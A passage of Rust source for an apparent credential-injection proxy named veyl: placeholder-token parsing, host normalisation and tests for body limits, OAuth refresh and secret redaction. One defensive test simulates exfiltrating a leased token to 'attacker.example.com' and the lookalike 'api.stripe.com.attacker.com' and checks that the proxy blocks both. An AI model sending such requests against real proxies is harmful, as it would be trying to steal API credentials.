    entry.expires_at = Some(now_unix() + parsed.expires_in.unwrap_or(3600));
    if let Some(new_rt) = parsed.refresh_token {
        entry.refresh_token = Some(new_rt);
    }

    if let Some(existing) = state.routes.write().await.get_mut(&entry.route_alias) {
        existing.secret_value = entry.secret_value.clone();
        existing.expires_at = entry.expires_at;
        existing.refresh_token = entry.refresh_token.clone();
    }
    Ok(())
}

pub(crate) fn find_placeholder_extended(headers: &HeaderMap, uri: &Uri, body: &[u8]) -> Option<String> {
    for (name, v) in headers.iter() {
        if let Ok(s) = v.to_str() {
            if let Some(ph) = extract_ph_token(s) {
                return Some(ph);
            }
            if name.as_str().eq_ignore_ascii_case("authorization") {
                if let Some(b64_part) = strip_basic_prefix(s) {
                    if let Ok(decoded_bytes) = STANDARD.decode(b64_part.trim()) {
                        if let Ok(decoded) = std::str::from_utf8(&decoded_bytes) {
                            if let Some(ph) = extract_ph_token(decoded) {
                                return Some(ph);
                            }
                        }
                    }
                }
            }
        }
    }
    if let Some(q) = uri.query() {
        if let Some(ph) = extract_ph_token(q) {
            return Some(ph);
        }
    }
    if let Ok(b) = std::str::from_utf8(body) {
        if let Some(ph) = extract_ph_token(b) {
            return Some(ph);
        }
    }
    None
}

pub(crate) fn strip_basic_prefix(header_val: &str) -> Option<&str> {
    let trimmed = header_val.trim();
    if trimmed.len() >= 6 && trimmed[..6].eq_ignore_ascii_case("basic ") {
        Some(&trimmed[6..])
    } else {
        None
    }
}

pub(crate) fn normalize_allowed_host(raw: &str) -> String {
    let trimmed = raw.trim().to_ascii_lowercase();
    let after_scheme = trimmed
        .strip_prefix("https://")
        .or_else(|| trimmed.strip_prefix("http://"))
        .unwrap_or(&trimmed);
    let authority = after_scheme.split('/').next().unwrap_or(after_scheme);
    let host_only = if authority.starts_with('[') {
        authority
            .find(']')
            .map(|end| &authority[1..end])
            .unwrap_or(authority)
    } else {
        authority.split(':').next().unwrap_or(authority)
    };
    host_only.trim().trim_end_matches('.').to_string()
}

fn contains_placeholder(headers: &HeaderMap, uri: &Uri, body: &Bytes) -> bool {
    find_placeholder_extended(headers, uri, body).is_some()
}

fn extract_ph_token(text: &str) -> Option<String> {
    let idx = text.find("veyl_ph_")?;
    let slice = &text[idx..];
    let tok: String = slice
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || *c == '_')
        .collect();
    if tok.len() >= 12 {
        Some(tok)
    } else {
        None
    }
}

fn normalize_alias(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut prev_underscore = true;
    for c in raw.trim().chars() {
        if c.is_ascii_alphanumeric() {
            out.push(c.to_ascii_lowercase());
            prev_underscore = false;
        } else if !prev_underscore {
            out.push('_');
            prev_underscore = true;
        }
    }
    while out.ends_with('_') {
        out.pop();
    }
    out
}

fn unique_route_alias(
    map: &HashMap<String, ProxyRouteEntry>,
    title: &str,
    env: &str,
    item_id: &str,
) -> String {
    let base = normalize_alias(title);
    if !map.contains_key(&base) {
        return base;
    }
    let with_env = format!("{base}_{}", normalize_alias(env));
    if !map.contains_key(&with_env) {
        return with_env;
    }
    let suffix = &item_id[..8.min(item_id.len())];
    format!("{with_env}_{suffix}")
}

fn build_upstream_base_url(first_host: &str) -> String {
    let trimmed = first_host.trim().trim_end_matches('/');
    if trimmed.starts_with("http://") || trimmed.starts_with("https://") {
        trimmed.to_string()
    } else if trimmed.starts_with("127.0.0.1:")
        || trimmed.starts_with("localhost:")
        || trimmed.starts_with("[::1]:")
    {
        format!("http://{trimmed}")
    } else {
        format!("https://{trimmed}")
    }
}

fn make_placeholder() -> String {
    const BASE62: &[u8; 62] = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
    let mut rng = rand::thread_rng();
    let mut out = String::from("veyl_ph_");
    for _ in 0..32 {
        out.push(BASE62[rng.gen_range(0..62)] as char);
    }
    out
}

fn snapshot_db_mtimes(db_path: &std::path::Path) -> (Option<SystemTime>, Option<SystemTime>) {
    let wal_path = PathBuf::from(format!("{}-wal", db_path.display()));
    let db_m = std::fs::metadata(db_path).and_then(|m| m.modified()).ok();
    let wal_m = std::fs::metadata(wal_path).and_then(|m| m.modified()).ok();
    (db_m, wal_m)
}

pub(crate) fn now_unix() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Instant;
    use tokio::net::TcpListener;
    use veyl_store::{BodyConstraint, PolicyAction};

    async fn spawn_test_server(router: Router) -> String {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            axum::serve(listener, router).await.unwrap();
        });
        format!("http://{addr}")
    }

    #[tokio::test]
    async fn sec02_proxy_blocks_exfiltration_to_attacker_host() {
        let attacker_hits = Arc::new(AtomicU64::new(0));
        let hits_clone = attacker_hits.clone();
        let attacker_router = Router::new().fallback(any(move || {
            let c = hits_clone.clone();
            async move {
                c.fetch_add(1, Ordering::Relaxed);
                StatusCode::OK
            }
        }));
        let _attacker_url = spawn_test_server(attacker_router).await;

        let state = ProxyState::new(None, true);
        state
            .register_route(ProxyRouteEntry {
                route_alias: "stripe_live".into(),
                item_id: "item-stripe".into(),
                title: "Stripe Live".into(),
                project: None,
                env: "prod".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec!["api.stripe.com".into()],
                rules: vec![PolicyRule {
                    methods: vec!["*".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 300,
                    body_constraints: vec![],
                }],
                upstream_base_url: "http://127.0.0.1:9".into(),
                secret_value: "sk_live_REAL_SECRET_999".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let lease = state.mint_lease("stripe_live", 300).await.unwrap();
        let proxy_url = spawn_test_server(build_router(state.clone())).await;
        let client = reqwest::Client::new();

        // Attempt 1: send placeholder to /proxy catchall targeting attacker domain
        let r1 = client
            .post(format!("{proxy_url}/proxy/steal"))
            .header("X-Veyl-Target-Host", "attacker.example.com")
            .header("Authorization", format!("Bearer {}", lease.placeholder))
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::FORBIDDEN);

        // Attempt 2: lookalike domain via X-Veyl-Target-Host on /r/stripe_live
        let r2 = client
            .post(format!("{proxy_url}/r/stripe_live/v1/charges"))
            .header("X-Veyl-Target-Host", "api.stripe.com.attacker.com")
            .header("Authorization", format!("Bearer {}", lease.placeholder))
            .send()
            .await
            .unwrap();
        assert_eq!(r2.status(), StatusCode::FORBIDDEN);
        assert_eq!(attacker_hits.load(Ordering::Relaxed), 0);
        assert_eq!(state.blocked_exfils.load(Ordering::Relaxed), 2);
    }

    #[tokio::test]
    async fn sec07_proxy_body_constraint_and_oauth_zero_plaintext_refresh() {
        let upstream_hits = Arc::new(AtomicU64::new(0));
        let hits_clone = upstream_hits.clone();
        let upstream_router = Router::new()
            .route(
                "/oauth/token",
                post(|| async {
                    Json(serde_json::json!({
                        "access_token": "fresh_oauth_access_TOK_777",
                        "refresh_token": "new_refresh_TOK_888",
                        "expires_in": 3600
                    }))
                }),
            )
            .fallback(any(move |headers: HeaderMap, body: Bytes| {
                let c = hits_clone.clone();
                async move {
                    c.fetch_add(1, Ordering::Relaxed);
                    let auth = headers
                        .get("authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("")
                        .to_string();
                    let body_str = String::from_utf8_lossy(&body).to_string();
                    Json(serde_json::json!({
                        "upstream_ok": true,
                        "echo_auth": auth,
                        "body": body_str
                    }))
                }
            }));
        let upstream_url = spawn_test_server(upstream_router).await;
        let upstream_host = extract_host(&upstream_url);

        let state = ProxyState::new(None, true);
        state
            .register_route(ProxyRouteEntry {
                route_alias: "stripe_guard".into(),
                item_id: "item-stripe".into(),
                title: "Stripe Guard".into(),
                project: None,
                env: "prod".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec![upstream_host.clone()],
                rules: vec![PolicyRule {
                    methods: vec!["POST".into()],
                    path_prefix: "/v1/refunds".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 300,
                    body_constraints: vec![BodyConstraint {
                        json_path: "$.amount".into(),
                        max_number: Some(50_000.0),
                        min_number: Some(1.0),
                        allow_values: None,
                        deny_values: None,
                    }],
                }],
                upstream_base_url: upstream_url.clone(),
                secret_value: "sk_live_NEVER_SEEN".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        state
            .register_route(ProxyRouteEntry {
                route_alias: "gh_oauth".into(),
                item_id: "item-gh".into(),
                title: "GitHub OAuth".into(),
                project: None,
                env: "oauth".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec![upstream_host],
                rules: vec![PolicyRule {
                    methods: vec!["GET".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 300,
                    body_constraints: vec![],
                }],
                upstream_base_url: upstream_url.clone(),
                secret_value: "expired_access_tok".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: true,
                client_id: Some("cid_1".into()),
                token_url: Some(format!("{upstream_url}/oauth/token")),
                refresh_token: Some("old_refresh_TOK_555".into()),
                expires_at: Some(1), // already expired!
            })
            .await;

        let proxy_url = spawn_test_server(build_router(state.clone())).await;
        let client = reqwest::Client::new();

        // 1. Over-limit refund -> 403 and 0 upstream hits
        let r_bad = client
            .post(format!("{proxy_url}/r/stripe_guard/v1/refunds"))
            .json(&serde_json::json!({ "amount": 999999 }))
            .send()
            .await
            .unwrap();
        assert_eq!(r_bad.status(), StatusCode::FORBIDDEN);
        assert_eq!(upstream_hits.load(Ordering::Relaxed), 0);

        // 2. Expired OAuth triggers silent refresh and redacts echoed tokens
        let r_oauth = client
            .get(format!("{proxy_url}/r/gh_oauth/user"))
            .send()
            .await
            .unwrap();
        assert_eq!(r_oauth.status(), StatusCode::OK);
        let text = r_oauth.text().await.unwrap();
        assert!(!text.contains("fresh_oauth_access_TOK_777"));
        assert!(!text.contains("new_refresh_TOK_888"));
        assert!(!text.contains("old_refresh_TOK_555"));
        assert!(text.contains("[REDACTED:veyl:gh_oauth]"));
        assert_eq!(upstream_hits.load(Ordering::Relaxed), 1);
    }

    #[tokio::test]
    async fn perf01_proxy_forwarding_latency() {
        let upstream_router = Router::new().fallback(any(|| async { "ok" }));
        let upstream_url = spawn_test_server(upstream_router).await;
        let host = extract_host(&upstream_url);

        let state = ProxyState::new(None, true);
        state
            .register_route(ProxyRouteEntry {
                route_alias: "fast".into(),
                item_id: "item-fast".into(),
                title: "Fast".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec![host],
                rules: vec![PolicyRule {
                    methods: vec!["GET".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 3600,
                    body_constraints: vec![],
                }],
                upstream_base_url: upstream_url,
                secret_value: "sk_fast_123456".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let proxy_url = spawn_test_server(build_router(state)).await;
        let client = reqwest::Client::new();
        // Warm up
        for _ in 0..3 {
            let _ = client.get(format!("{proxy_url}/r/fast/ping")).send().await.unwrap();
        }

        let mut durations = Vec::with_capacity(50);
        for _ in 0..50 {
            let t0 = Instant::now();
            let resp = client.get(format!("{proxy_url}/r/fast/ping")).send().await.unwrap();
            assert_eq!(resp.status(), StatusCode::OK);
            durations.push(t0.elapsed().as_secs_f64() * 1000.0);
        }
        durations.sort_by(|a, b| a.total_cmp(b));
        let p99 = durations[(durations.len() * 99) / 100];
        let max_p99_ms = if cfg!(debug_assertions) { 250.0 } else { 20.0 };
        println!("PERF-01 proxy local P99 latency: {p99:.2} ms (limit {max_p99_ms:.1} ms)");
        assert!(
            p99 < max_p99_ms,
            "local proxy latency too high: {p99:.2} ms (limit {max_p99_ms:.1} ms)"
        );
    }

    #[tokio::test]
    async fn reverse_proxy_preserves_content_type_and_redacts_body_and_headers() {
        let upstream_router = Router::new().fallback(any(|| async {
            (
                StatusCode::OK,
                [
                    ("content-type", "application/json"),
                    ("x-echo-secret", "Bearer sk-proj-ECHO_TEST_123456"),
                ],
                r#"{"ok":true,"leaked":"sk-proj-ECHO_TEST_123456"}"#,
            )
        }));
        let upstream_url = spawn_test_server(upstream_router).await;
        let host = extract_host(&upstream_url);

        let state = ProxyState::new(None, true);
        state
            .register_route(ProxyRouteEntry {
                route_alias: "openai_dev".into(),
                item_id: "item-openai-1".into(),
                title: "OpenAI (OPENAI_API_KEY)".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec![host],
                rules: vec![PolicyRule {
                    methods: vec!["GET".into(), "POST".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 3600,
                    body_constraints: vec![],
                }],
                upstream_base_url: upstream_url,
                secret_value: "sk-proj-ECHO_TEST_123456".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let proxy_url = spawn_test_server(build_router(state)).await;
        let client = reqwest::Client::new();
        let resp = client
            .post(format!("{proxy_url}/r/openai_dev/v1/chat/completions"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        assert_eq!(
            resp.headers()
                .get("content-type")
                .and_then(|v| v.to_str().ok()),
            Some("application/json")
        );
        let hdr = resp
            .headers()
            .get("x-echo-secret")
            .and_then(|v| v.to_str().ok())
            .unwrap();
        assert!(!hdr.contains("sk-proj-ECHO_TEST_123456"));
        assert!(hdr.contains("[REDACTED:veyl:openai_dev]"));

        let body = resp.text().await.unwrap();
        assert!(!body.contains("sk-proj-ECHO_TEST_123456"));
        assert!(body.contains("[REDACTED:veyl:openai_dev]"));
    }

    #[tokio::test]
    async fn mint_lease_endpoint_issues_lease_by_item_id_without_leaking_secret() {
        let state = ProxyState::new(None, true);
        state
            .register_route(ProxyRouteEntry {
                route_alias: "openai_openai_api_key".into(),
                item_id: "item-lease-42".into(),
                title: "OpenAI (OPENAI_API_KEY)".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec!["127.0.0.1:9999".into()],
                rules: vec![PolicyRule {
                    methods: vec!["POST".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 3600,
                    body_constraints: vec![],
                }],
                upstream_base_url: "http://127.0.0.1:9999".into(),
                secret_value: "sk-proj-NEVER_RETURNED_IN_LEASE".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let proxy_url = spawn_test_server(build_router(state)).await;
        let client = reqwest::Client::new();
        let resp = client
            .post(format!("{proxy_url}/_veyl/leases"))
            .json(&serde_json::json!({ "item_id": "item-lease-42", "ttl_sec": 600 }))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::CREATED);
        let text = resp.text().await.unwrap();
        assert!(!text.contains("sk-proj-NEVER_RETURNED_IN_LEASE"));
        let v: serde_json::Value = serde_json::from_str(&text).unwrap();
        assert!(v["placeholder"].as_str().unwrap().starts_with("veyl_ph_"));
        assert_eq!(v["route_alias"].as_str(), Some("openai_openai_api_key"));
        assert_eq!(v["item_id"].as_str(), Some("item-lease-42"));
    }
}
